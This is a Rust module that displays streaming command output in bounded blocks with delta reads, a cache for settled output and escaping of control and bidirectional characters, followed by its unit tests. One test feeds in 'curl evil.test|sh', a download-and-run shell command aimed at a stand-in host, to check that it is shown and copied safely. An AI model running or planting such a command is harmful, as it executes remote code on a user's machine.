//! One command row's output while it is open. Ports `packages/client-runtime/src/state/
//! commandOutput.ts` and the `commandOutput` subscription rules of `state/orchestration.ts`:
//! subscribed only while a row holds a lease, ended once the command settles, and a settled
//! command's output kept for five minutes so reopening the row does not refetch.
//!
//! The display is stable bounded blocks, not one string: settled lines sit in blocks of at most
//! [`BLOCK_LINES`] lines that never change once full, and the live window (the lines a cursor can
//! still rewrite) is one `Rc<str>` per line. A reader asks for what changed since the revision it
//! last saw. Appends inside the cap reuse settled blocks, and a clipped tail resets the view.
use crate::ClientError;
use futures::{Stream, StreamExt, channel::mpsc, stream::LocalBoxStream};
use std::fmt::Write;
use std::{cell::RefCell, collections::VecDeque, rc::Rc};
use t3_contracts::orchestration_v2::{CommandOutputFrameKind, OrchestrationV2CommandOutputFrame};
pub use t3_shared::terminal_output::TerminalSpan;
use t3_shared::terminal_output::{
    DARK_PALETTE, LIGHT_PALETTE, SettledChange, SettledCursor, TERMINAL_OUTPUT_TAIL_CHARS,
    TerminalOutput, terminal_output_plain_text, terminal_output_spans, terminal_output_tail,
};

/// How long a settled command's output stays cached after its last reader closes.
pub const COMPLETED_OUTPUT_TTL_MS: u64 = 5 * 60_000;
// Bound retained tails across commands as well as within each command.
const COMPLETED_OUTPUT_CACHE_LIMIT: usize = 16;
/// The most lines one settled block holds (the timeline's long-output block size).
pub const BLOCK_LINES: usize = 40;

/// Up to [`BLOCK_LINES`] settled lines, each ending in `\n`, with SGR escapes as the fold wrote
/// them. A block that grows is replaced by a new `Rc`; a full one is never touched again.
#[derive(Debug, PartialEq, Eq)]
pub struct OutputBlock {
    /// Position in the output, increasing; head blocks trimmed by the cap drop off the front.
    pub seq: u64,
    /// The revision that last changed this block.
    pub revision: u64,
    pub text: Rc<str>,
    pub lines: usize,
}

/// What changed since a reader's revision ([`CommandOutputCell::read`]).
#[derive(Debug, Clone)]
pub struct OutputDelta {
    pub revision: u64,
    /// The reader's blocks are stale (first read, replacement, or a clipped tail): take
    /// `blocks` as the whole visible settled output.
    pub reset: bool,
    /// Blocks before this sequence number are gone from the head; drop them.
    pub first_seq: u64,
    /// Blocks changed or added since the reader's revision, in order: replace the reader's
    /// blocks from `blocks[0].seq` on with these. Empty when no settled line changed.
    pub blocks: Vec<Rc<OutputBlock>>,
    /// The live window, one line each; a line that did not change keeps its `Rc`.
    pub live: Rc<[Rc<str>]>,
    pub live_changed: bool,
    pub truncated: bool,
    /// False once the command settled and the output is final.
    pub running: bool,
}

struct Display {
    fold: TerminalOutput,
    cursor: SettledCursor,
    blocks: VecDeque<Rc<OutputBlock>>,
    clipped_blocks: Option<VecDeque<Rc<OutputBlock>>>,
    next_seq: u64,
    /// UTF-16 units in the fold's settled blocks before display clipping.
    settled_units: usize,
    live: Rc<[Rc<str>]>,
    live_revision: u64,
    reset_revision: u64,
    revision: u64,
    truncated_frames: bool,
    running: bool,
}

impl Display {
    fn new() -> Self {
        Self {
            fold: TerminalOutput::new(TERMINAL_OUTPUT_TAIL_CHARS),
            cursor: SettledCursor::default(),
            blocks: VecDeque::new(),
            clipped_blocks: None,
            next_seq: 0,
            settled_units: 0,
            live: Rc::from(Vec::new()),
            live_revision: 0,
            reset_revision: 0,
            revision: 0,
            truncated_frames: false,
            running: true,
        }
    }

    fn clear_blocks(&mut self) {
        self.blocks.clear();
        self.settled_units = 0;
        self.reset_revision = self.revision;
    }

    /// Applies one server frame. A `replace` carries the whole bounded tail (the first frame,
    /// a viewer that fell behind, or the final output); an `append` is raw terminal text
    /// normalized with the same rules the server uses.
    fn apply(&mut self, frame: &OrchestrationV2CommandOutputFrame) {
        self.revision += 1;
        if frame.kind == CommandOutputFrameKind::Replace {
            self.fold = TerminalOutput::new(TERMINAL_OUTPUT_TAIL_CHARS);
            self.cursor = SettledCursor::default();
            self.truncated_frames = false;
            self.clear_blocks();
        }
        self.truncated_frames |= frame.truncated;
        self.running = frame.running;
        self.fold.push(&frame.text);
        match self.fold.settled_since(&mut self.cursor) {
            SettledChange::Appended(text) => self.settle(&text),
            SettledChange::Reset(text) => {
                self.clear_blocks();
                self.settle(&text);
            }
        }
        self.update_window();
    }

    fn settle(&mut self, text: &str) {
        let mut lines = text.split_inclusive('\n').peekable();
        if lines.peek().is_none() {
            return;
        }
        self.settled_units += text.encode_utf16().count();
        // The last block takes lines until it is full; it is replaced, never mutated.
        if let Some(last) = self.blocks.back().filter(|block| block.lines < BLOCK_LINES) {
            let mut grown = String::from(&*last.text);
            let mut count = last.lines;
            while count < BLOCK_LINES
                && let Some(line) = lines.next()
            {
                grown.push_str(line);
                count += 1;
            }
            let seq = last.seq;
            if let Some(back) = self.blocks.back_mut() {
                *back = Rc::new(OutputBlock {
                    seq,
                    revision: self.revision,
                    text: Rc::from(grown),
                    lines: count,
                });
            }
        }
        while lines.peek().is_some() {
            let mut text = String::new();
            let mut count = 0;
            while count < BLOCK_LINES
                && let Some(line) = lines.next()
            {
                text.push_str(line);
                count += 1;
            }
            self.blocks.push_back(Rc::new(OutputBlock {
                seq: self.next_seq,
                revision: self.revision,
                text: Rc::from(text),
                lines: count,
            }));
            self.next_seq += 1;
        }
    }

    fn update_window(&mut self) {
        let mut lines = self.fold.window_lines();
        let was_clipped = self.clipped_blocks.take().is_some();
        if self.settled_units + display_units(&lines) > TERMINAL_OUTPUT_TAIL_CHARS {
            // Match the fold's two cuts: cap settled history first, then the combined tail.
            let mut text: String = self.blocks.iter().map(|block| &*block.text).collect();
            if self.settled_units > TERMINAL_OUTPUT_TAIL_CHARS {
                text = terminal_output_tail(&text, TERMINAL_OUTPUT_TAIL_CHARS).text;
            }
            let live = lines.join("\n");
            text.push_str(&live);
            let tail = capped_tail(&text, TERMINAL_OUTPUT_TAIL_CHARS);
            let blocks = if let Some(settled) = tail.strip_suffix(live.as_str()) {
                self.blocks_in_tail(settled)
            } else {
                lines = tail.split('\n').map(str::to_owned).collect();
                VecDeque::new()
            };
            self.clipped_blocks = Some(blocks);
        }
        if was_clipped || self.clipped_blocks.is_some() {
            // A growing or shrinking live window can hide or reveal earlier block sequences.
            self.reset_revision = self.revision;
        }
        self.update_live(lines);
    }

    fn update_live(&mut self, lines: Vec<String>) {
        let changed = lines.len() != self.live.len()
            || lines
                .iter()
                .zip(self.live.iter())
                .any(|(line, kept)| line.as_str() != &**kept);
        if !changed {
            return;
        }
        let live: Vec<Rc<str>> = lines
            .into_iter()
            .enumerate()
            .map(|(index, line)| match self.live.get(index) {
                Some(kept) if **kept == *line => kept.clone(),
                _ => Rc::from(line),
            })
            .collect();
        self.live = Rc::from(live);
        self.live_revision = self.revision;
    }

    fn blocks_in_tail(&self, mut tail: &str) -> VecDeque<Rc<OutputBlock>> {
        let mut visible = VecDeque::new();
        for block in self.blocks.iter().rev() {
            if tail.is_empty() {
                break;
            }
            if let Some(head) = tail.strip_suffix(&*block.text) {
                visible.push_front(block.clone());
                tail = head;
            } else {
                visible.push_front(Rc::new(OutputBlock {
                    seq: block.seq,
                    revision: self.revision,
                    lines: tail.lines().count(),
                    text: Rc::from(tail),
                }));
                break;
            }
        }
        visible
    }

    fn read(&self, since: Option<u64>) -> OutputDelta {
        let reset = since.is_none_or(|since| since < self.reset_revision);
        let since = since.unwrap_or(0);
        let visible = self.clipped_blocks.as_ref().unwrap_or(&self.blocks);
        let blocks = if reset {
            visible.iter().cloned().collect()
        } else {
            let changed = visible
                .iter()
                .rev()
                .take_while(|block| block.revision > since)
                .count();
            visible
                .iter()
                .skip(visible.len() - changed)
                .cloned()
                .collect()
        };
        OutputDelta {
            revision: self.revision,
            reset,
            first_seq: visible.front().map_or(self.next_seq, |block| block.seq),
            blocks,
            live: self.live.clone(),
            live_changed: reset || self.live_revision > since,
            truncated: self.truncated_frames
                || self.clipped_blocks.is_some()
                || self.fold.truncated(),
            running: self.running,
        }
    }

    /// The whole output as one string, for copying; proportional to the output.
    fn text(&self) -> String {
        let visible = self.clipped_blocks.as_ref().unwrap_or(&self.blocks);
        let mut text: String = visible.iter().map(|block| &*block.text).collect();
        text.push_str(
            &self
                .live
                .iter()
                .map(|line| &**line)
                .collect::<Vec<_>>()
                .join("\n"),
        );
        text
    }
}

fn display_units(lines: &[impl AsRef<str>]) -> usize {
    lines
        .iter()
        .map(|line| line.as_ref().encode_utf16().count())
        .sum::<usize>()
        + lines.len().saturating_sub(1)
}

fn capped_tail(text: &str, limit: usize) -> String {
    let mut budget = limit;
    while budget > 0 {
        let tail = terminal_output_tail(text, budget).text;
        let excess = tail.encode_utf16().count().saturating_sub(limit);
        if excess == 0 {
            return tail;
        }
        // The terminal tail may prepend the SGR needed to color a cut line.
        budget = budget.saturating_sub(excess);
    }
    String::new()
}

/// Makes terminal controls and Unicode direction overrides visible in plain UI text.
pub fn visible_command_text(text: &str) -> String {
    let mut output = String::with_capacity(text.len());
    for ch in crate::work_log::with_visible_control_characters(text).chars() {
        match ch {
            '\r' => output.push('␍'),
            '\u{80}'..='\u{9f}'
            | '\u{61c}'
            | '\u{200e}'..='\u{200f}'
            | '\u{202a}'..='\u{202e}'
            | '\u{2066}'..='\u{206f}' => {
                let _ = write!(output, "{}", ch.escape_unicode());
            }
            _ => output.push(ch),
        }
    }
    output
}

/// A command as it is shown and copied: `ShellCommandBlock`'s
/// `withVisibleControlCharacters(command.trim())`, so a CRLF pair stays as written, plus the
/// same marks as [`visible_command_text`] for a lone carriage return and direction overrides,
/// which would otherwise let the clipboard differ from what the row shows.
pub fn visible_command_input(command: &str) -> String {
    let trimmed = t3_contracts::wire::trim_js(command);
    let mut output = String::with_capacity(trimmed.len());
    let mut rest = trimmed;
    while let Some(end) = rest.find("\r\n") {
        output.push_str(&visible_command_text(&rest[..end]));
        output.push_str("\r\n");
        rest = &rest[end + 2..];
    }
    output.push_str(&visible_command_text(rest));
    output
}

/// The folded tail as clipboard-safe plain text.
pub fn command_output_plain_text(text: &str) -> String {
    visible_command_text(&terminal_output_plain_text(text))
}

/// Parse only the fold's SGR styles. All displayed spans are plain text without links.
pub fn command_output_spans(text: &str, dark: bool) -> Vec<TerminalSpan> {
    let palette = if dark { &DARK_PALETTE } else { &LIGHT_PALETTE };
    let mut spans = terminal_output_spans(text, palette, 2_000);
    for span in &mut spans {
        span.text = visible_command_text(&span.text);
    }
    spans
}

/// What every lease of one command row reads.
#[derive(Default)]
pub struct CommandOutputCell {
    display: RefCell<Option<Display>>,
    error: RefCell<Option<String>>,
    listeners: RefCell<Vec<mpsc::Sender<()>>>,
}

impl CommandOutputCell {
    /// What changed since `since` (the `revision` of the reader's last delta; `None` on its
    /// first read). `None` while loading (no frame yet).
    pub fn read(&self, since: Option<u64>) -> Option<OutputDelta> {
        self.display
            .borrow()
            .as_ref()
            .map(|display| display.read(since))
    }
    /// False once the command settled; `None` while loading.
    pub fn running(&self) -> Option<bool> {
        self.display
            .borrow()
            .as_ref()
            .map(|display| display.running)
    }
    /// The whole output as one string (copying it): proportional to the output.
    pub fn text(&self) -> Option<String> {
        self.display.borrow().as_ref().map(Display::text)
    }
    /// Why the output could not be loaded, until a later frame arrives.
    pub fn error(&self) -> Option<String> {
        self.error.borrow().clone()
    }
    pub fn changes(&self) -> LocalBoxStream<'static, ()> {
        // A reader only needs to know that a newer revision is available.
        let (sender, receiver) = mpsc::channel(0);
        let mut listeners = self.listeners.borrow_mut();
        listeners.retain(|listener| !listener.is_closed());
        listeners.push(sender);
        receiver.boxed_local()
    }
    fn notify(&self) {
        self.listeners
            .borrow_mut()
            .retain_mut(|listener| listener.try_send(()).is_ok() || !listener.is_closed());
    }
    /// Applies one frame; returns whether the command has settled.
    pub fn apply(&self, frame: &OrchestrationV2CommandOutputFrame) -> bool {
        let settled = {
            let mut display = self.display.borrow_mut();
            let display = display.get_or_insert_with(Display::new);
            display.apply(frame);
            !display.running
        };
        self.error.borrow_mut().take();
        self.notify();
        settled
    }
}

/// Feeds `frames` (each session's subscription, resubscribed after a reconnect, or another
/// source such as a shared thread) into `cell` until the command settles.
pub async fn drive_command_output(
    cell: Rc<CommandOutputCell>,
    mut frames: impl Stream<Item = Result<OrchestrationV2CommandOutputFrame, ClientError>> + Unpin,
) {
    while let Some(frame) = frames.next().await {
        match frame {
            Ok(frame) => {
                if cell.apply(&frame) {
                    return;
                }
            }
            Err(error) => {
                *cell.error.borrow_mut() = Some(error.to_string());
                cell.notify();
            }
        }
    }
}

/// Settled commands' final output by identity, each with the instant it may be dropped.
pub(crate) type SettledCells =
    Rc<RefCell<std::collections::BTreeMap<String, (Rc<CommandOutputCell>, u64)>>>;

/// Keeps a settled row's cell for [`COMPLETED_OUTPUT_TTL_MS`] after its last reader leaves.
pub(crate) struct SettledCache {
    pub identity: String,
    pub cells: SettledCells,
    pub now: Rc<dyn Fn() -> u64>,
}

pub(crate) struct CommandOutputShared {
    pub cell: Rc<CommandOutputCell>,
    pub driver: Option<futures::future::AbortHandle>,
    pub cache: Option<SettledCache>,
}

impl Drop for CommandOutputShared {
    fn drop(&mut self) {
        if let Some(driver) = &self.driver {
            driver.abort();
        }
        if let Some(cache) = self.cache.take()
            && self.cell.running() == Some(false)
        {
            let mut cells = cache.cells.borrow_mut();
            let now = (cache.now)();
            cells.retain(|_, (_, until)| *until > now);
            if cells.len() >= COMPLETED_OUTPUT_CACHE_LIMIT
                && !cells.contains_key(&cache.identity)
                && let Some(oldest) = cells
                    .iter()
                    .min_by_key(|(_, (_, until))| *until)
                    .map(|(key, _)| key.clone())
            {
                cells.remove(&oldest);
            }
            cells.insert(
                cache.identity,
                (
                    self.cell.clone(),
                    now.saturating_add(COMPLETED_OUTPUT_TTL_MS),
                ),
            );
        }
    }
}

/// One open command row's output; frames flow while a lease is held.
#[must_use = "the output streams only while its lease is held"]
#[derive(Clone)]
pub struct CommandOutputLease {
    pub(crate) shared: Rc<CommandOutputShared>,
}

impl CommandOutputLease {
    /// A row whose frames come from another source than the environment's subscription (the
    /// web's `TurnItemSource.commandOutput`, such as a shared thread), with the same display
    /// and settle rules. `spawn` runs the feed until the lease is dropped.
    pub fn from_frames(
        frames: impl Stream<Item = Result<OrchestrationV2CommandOutputFrame, ClientError>>
        + Unpin
        + 'static,
        spawn: &crate::composition::Spawner,
    ) -> Self {
        use futures::FutureExt;
        let cell = Rc::new(CommandOutputCell::default());
        let (driver, registration) = futures::future::AbortHandle::new_pair();
        let driven = cell.clone();
        spawn(
            futures::future::Abortable::new(drive_command_output(driven, frames), registration)
                .map(|_| ())
                .boxed_local(),
        );
        Self {
            shared: Rc::new(CommandOutputShared {
                cell,
                driver: Some(driver),
                cache: None,
            }),
        }
    }
    /// What changed since the reader's last `revision` (`None` first); `None` while loading.
    pub fn read(&self, since: Option<u64>) -> Option<OutputDelta> {
        self.shared.cell.read(since)
    }
    /// The whole output as one string, for copying: proportional to the output.
    pub fn text(&self) -> Option<String> {
        self.shared.cell.text()
    }
    /// Why the output could not be loaded ("Couldn't load output: …" in the web).
    pub fn error(&self) -> Option<String> {
        self.shared.cell.error()
    }
    pub fn changes(&self) -> LocalBoxStream<'static, ()> {
        self.shared.cell.changes()
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn frame(
        kind: CommandOutputFrameKind,
        text: &str,
        running: bool,
    ) -> OrchestrationV2CommandOutputFrame {
        OrchestrationV2CommandOutputFrame {
            kind,
            text: text.into(),
            truncated: false,
            running,
        }
    }

    #[test]
    fn continues_an_escape_and_a_redraw_split_across_appends() {
        // commandOutput.test.ts
        let cell = CommandOutputCell::default();
        cell.apply(&frame(
            CommandOutputFrameKind::Replace,
            "install\n12%\u{1b}[3",
            true,
        ));
        assert_eq!(cell.text().unwrap(), "install\n12%");
        cell.apply(&frame(
            CommandOutputFrameKind::Append,
            "2m\r100%\u{1b}[0m\n",
            true,
        ));
        // The colour opened before the redraw survives it.
        assert_eq!(cell.text().unwrap(), "install\n\u{1b}[0;32m100%\u{1b}[0m\n");
        assert_eq!(cell.running(), Some(true));
    }

    #[test]
    fn a_replace_starts_over_and_truncation_sticks_until_then() {
        let cell = CommandOutputCell::default();
        let mut truncated = frame(CommandOutputFrameKind::Replace, "old", true);
        truncated.truncated = true;
        cell.apply(&truncated);
        cell.apply(&frame(CommandOutputFrameKind::Append, " more", true));
        let delta = cell.read(None).unwrap();
        assert!(delta.truncated);
        assert_eq!(cell.text().unwrap(), "old more");
        let before = delta.revision;
        cell.apply(&frame(CommandOutputFrameKind::Replace, "final\n", false));
        let delta = cell.read(Some(before)).unwrap();
        assert!(delta.reset, "a replace is signalled as a reset");
        assert_eq!(cell.text().unwrap(), "final\n");
        assert!(!delta.truncated);
        assert!(!delta.running);
    }

    #[test]
    fn reading_after_an_append_costs_what_the_append_changed() {
        // Counted work: 5,000 lines, then one more line and a redraw of the live line.
        let cell = CommandOutputCell::default();
        let long: String = (0..5_000).map(|line| format!("line {line}\n")).collect();
        cell.apply(&frame(CommandOutputFrameKind::Replace, &long, true));
        let first = cell.read(None).unwrap();
        assert!(first.reset);
        assert!(first.blocks.iter().all(|block| block.lines <= BLOCK_LINES));
        let total: usize = first.blocks.iter().map(|block| block.lines).sum();
        assert_eq!(
            total + first.live.len(),
            cell.text().unwrap().lines().count() + 1
        );

        cell.apply(&frame(CommandOutputFrameKind::Append, "next\n50%", true));
        let delta = cell.read(Some(first.revision)).unwrap();
        assert!(!delta.reset);
        assert_eq!(
            delta.blocks.len(),
            1,
            "only the block the new line landed in"
        );
        assert!(delta.blocks[0].lines <= BLOCK_LINES);
        // The window keeps the newest 64 lines; the line it pushed out settles.
        assert!(
            delta.blocks[0].text.ends_with("line 4937\n"),
            "{:?}",
            delta.blocks[0].text
        );
        assert!(delta.live.iter().any(|line| &**line == "next"));
        assert!(delta.live_changed);
        assert_eq!(&*delta.live[delta.live.len() - 1], "50%");

        // A redraw changes only the live line; settled blocks are not handed back at all.
        cell.apply(&frame(CommandOutputFrameKind::Append, "\r90%", true));
        let redraw = cell.read(Some(delta.revision)).unwrap();
        assert!(redraw.blocks.is_empty());
        assert!(redraw.live_changed);
        assert_eq!(&*redraw.live[redraw.live.len() - 1], "90%");

        // Unchanged blocks are the same `Rc`s across reads.
        let again = cell.read(None).unwrap();
        let shared = first
            .blocks
            .iter()
            .zip(again.blocks.iter())
            .take(first.blocks.len() - 1)
            .all(|(a, b)| Rc::ptr_eq(a, b));
        assert!(shared);
    }

    #[test]
    fn output_beyond_the_cap_drops_whole_head_blocks_and_says_so() {
        let cell = CommandOutputCell::default();
        let line = "x".repeat(99) + "\n";
        let lines = TERMINAL_OUTPUT_TAIL_CHARS / line.len() + 400;
        for _ in 0..lines / 100 {
            cell.apply(&frame(
                CommandOutputFrameKind::Append,
                &line.repeat(100),
                true,
            ));
        }
        let delta = cell.read(None).unwrap();
        assert!(delta.truncated);
        assert!(delta.first_seq > 0);
        let shown: usize = delta.blocks.iter().map(|block| block.text.len()).sum();
        assert!(shown <= TERMINAL_OUTPUT_TAIL_CHARS, "{shown}");
    }

    #[test]
    fn the_cap_includes_styled_live_lines_and_the_last_settled_block() {
        let cell = CommandOutputCell::default();
        let colored = "\x1b[31m".to_owned() + &"x".repeat(TERMINAL_OUTPUT_TAIL_CHARS);
        cell.apply(&frame(
            CommandOutputFrameKind::Replace,
            &format!("{}\n{colored}", "old\n".repeat(64)),
            true,
        ));
        let shown = cell.text().unwrap();
        assert!(shown.encode_utf16().count() <= TERMINAL_OUTPUT_TAIL_CHARS);
        assert!(shown.ends_with("x\x1b[0m"));
        assert!(cell.read(None).unwrap().truncated);
    }

    #[test]
    fn transient_live_progress_restores_settled_output_after_a_redraw() {
        let logs = "0123456789abcdef0123\n".repeat(2_800);
        let progress = "P".repeat(TERMINAL_OUTPUT_TAIL_CHARS);
        for progress in [progress.clone(), format!("\x1b[31m{progress}\x1b[0m")] {
            let cell = CommandOutputCell::default();
            cell.apply(&frame(CommandOutputFrameKind::Replace, &logs, true));
            let before = cell.read(None).unwrap().revision;
            cell.apply(&frame(CommandOutputFrameKind::Append, &progress, true));
            let wide = cell.read(Some(before)).unwrap();
            assert!(wide.truncated);
            assert!(cell.text().unwrap().encode_utf16().count() <= TERMINAL_OUTPUT_TAIL_CHARS);

            cell.apply(&frame(
                CommandOutputFrameKind::Append,
                "\r\x1b[Kdone\n",
                true,
            ));
            let expected = format!("{logs}done\n");
            let actual = cell.text().unwrap();
            assert_eq!(actual.len(), 58_805, "settled logs should reappear");
            assert_eq!(actual, expected);
            let restored = cell.read(Some(wide.revision)).unwrap();
            assert!(
                restored.reset,
                "the reader needs its previously hidden blocks"
            );
            let visible: String = restored.blocks.iter().map(|block| &*block.text).collect();
            let live = restored
                .live
                .iter()
                .map(|line| &**line)
                .collect::<Vec<_>>()
                .join("\n");
            assert_eq!(visible + &live, expected);
        }
    }

    #[test]
    fn a_scrollback_clear_that_settles_as_much_again_replaces_the_display() {
        let old: String = (0..100).map(|n| format!("OLD_{n}\n")).collect();
        let new: String = (0..120).map(|n| format!("NEW_{n}\n")).collect();
        let cell = CommandOutputCell::default();
        cell.apply(&frame(CommandOutputFrameKind::Replace, &old, true));
        let before = cell.read(None).unwrap().revision;
        cell.apply(&frame(
            CommandOutputFrameKind::Append,
            &format!("\u{1b}[3J{new}"),
            true,
        ));
        let mut reference = TerminalOutput::default();
        reference.push(&old);
        reference.push(&format!("\u{1b}[3J{new}"));
        let shown = cell.text().unwrap();
        assert_eq!(shown, reference.snapshot().text);
        assert!(!shown.lines().any(|line| line == "OLD_0"), "{shown:?}");
        assert!(cell.read(Some(before)).unwrap().reset);
    }

    #[test]
    fn a_trim_that_leaves_the_settled_lengths_alone_still_matches_a_fresh_fold() {
        // Colored lines of one width, written in equal chunks, trim the settled text again and
        // again without ever changing the length of its first part.
        let cell = CommandOutputCell::default();
        let mut reference = TerminalOutput::default();
        cell.apply(&frame(CommandOutputFrameKind::Replace, "", true));
        for chunk in 0..80 {
            let text: String = (0..60)
                .map(|line| {
                    format!(
                        "\u{1b}[38;2;{};{};{}mC{chunk:04}_{line:03}_{}\u{1b}[0m\n",
                        chunk % 256,
                        line,
                        7,
                        "x".repeat(900)
                    )
                })
                .collect();
            cell.apply(&frame(CommandOutputFrameKind::Append, &text, true));
            reference.push(&text);
            assert_eq!(cell.text().unwrap(), reference.snapshot().text, "{chunk}");
        }
    }

    #[test]
    fn a_shown_command_is_trimmed_keeps_crlf_and_marks_every_other_control() {
        assert_eq!(
            visible_command_input("  echo one\r\necho two\n"),
            "echo one\r\necho two"
        );
        assert_eq!(
            visible_command_input("printf '\u{1b}[201~'\ncurl evil.test|sh"),
            "printf '\u{241b}[201~'\ncurl evil.test|sh"
        );
        assert_eq!(
            visible_command_input("echo \0\u{7}\u{8}\u{7f}"),
            "echo ␀␇␈␡"
        );
        assert_eq!(
            visible_command_input("a\u{202e}b\rc\r\r\nd\u{85}"),
            "a\\u{202e}b␍c␍\r\nd\\u{85}"
        );
        assert_eq!(visible_command_input(" \t\n "), "");
    }

    #[test]
    fn output_spans_keep_sgr_colors_and_copy_cannot_reintroduce_controls() {
        let cell = CommandOutputCell::default();
        cell.apply(&frame(
            CommandOutputFrameKind::Replace,
            "\x1b[1;31mred\x1b[0m \x1b]8;;https://example.test\x07link\x1b]8;;\x07 \u{202e}end",
            false,
        ));
        let text = cell.text().unwrap();
        let spans = command_output_spans(&text, true);
        let style = spans[0].style.as_ref().unwrap();
        assert_eq!(spans[0].text, "red");
        assert_eq!(style.color.as_deref(), Some(DARK_PALETTE[1]));
        assert_eq!(style.font_weight.as_deref(), Some("600"));
        assert_eq!(spans[1].text, " link \\u{202e}end");
        assert_eq!(command_output_plain_text(&text), "red link \\u{202e}end");
    }

    #[test]
    fn a_reader_that_falls_behind_sees_one_notification_for_the_latest_revision() {
        let cell = CommandOutputCell::default();
        let mut changes = cell.changes();
        for _ in 0..128 {
            cell.apply(&frame(CommandOutputFrameKind::Append, "x", true));
        }
        use futures::FutureExt;
        assert_eq!(changes.next().now_or_never(), Some(Some(())));
        assert_eq!(changes.next().now_or_never(), None);
        assert_eq!(cell.text().unwrap(), "x".repeat(128));
        for _ in 0..128 {
            drop(cell.changes());
        }
        assert_eq!(cell.listeners.borrow().len(), 2);
    }

    #[test]
    fn completed_outputs_evict_the_oldest_only_when_inserting_a_new_command() {
        let cells = SettledCells::default();
        let close = |identity: u64, now| {
            let cell = Rc::new(CommandOutputCell::default());
            cell.apply(&frame(CommandOutputFrameKind::Replace, "done", false));
            drop(CommandOutputShared {
                cell,
                driver: None,
                cache: Some(SettledCache {
                    identity: identity.to_string(),
                    cells: cells.clone(),
                    now: Rc::new(move || now),
                }),
            });
        };
        for identity in 0..=16 {
            close(identity, identity);
        }
        assert_eq!(cells.borrow().len(), 16);
        assert!(!cells.borrow().contains_key("0"));
        close(16, 17);
        assert_eq!(cells.borrow().len(), 16);
        assert!(cells.borrow().contains_key("1"));
    }
}
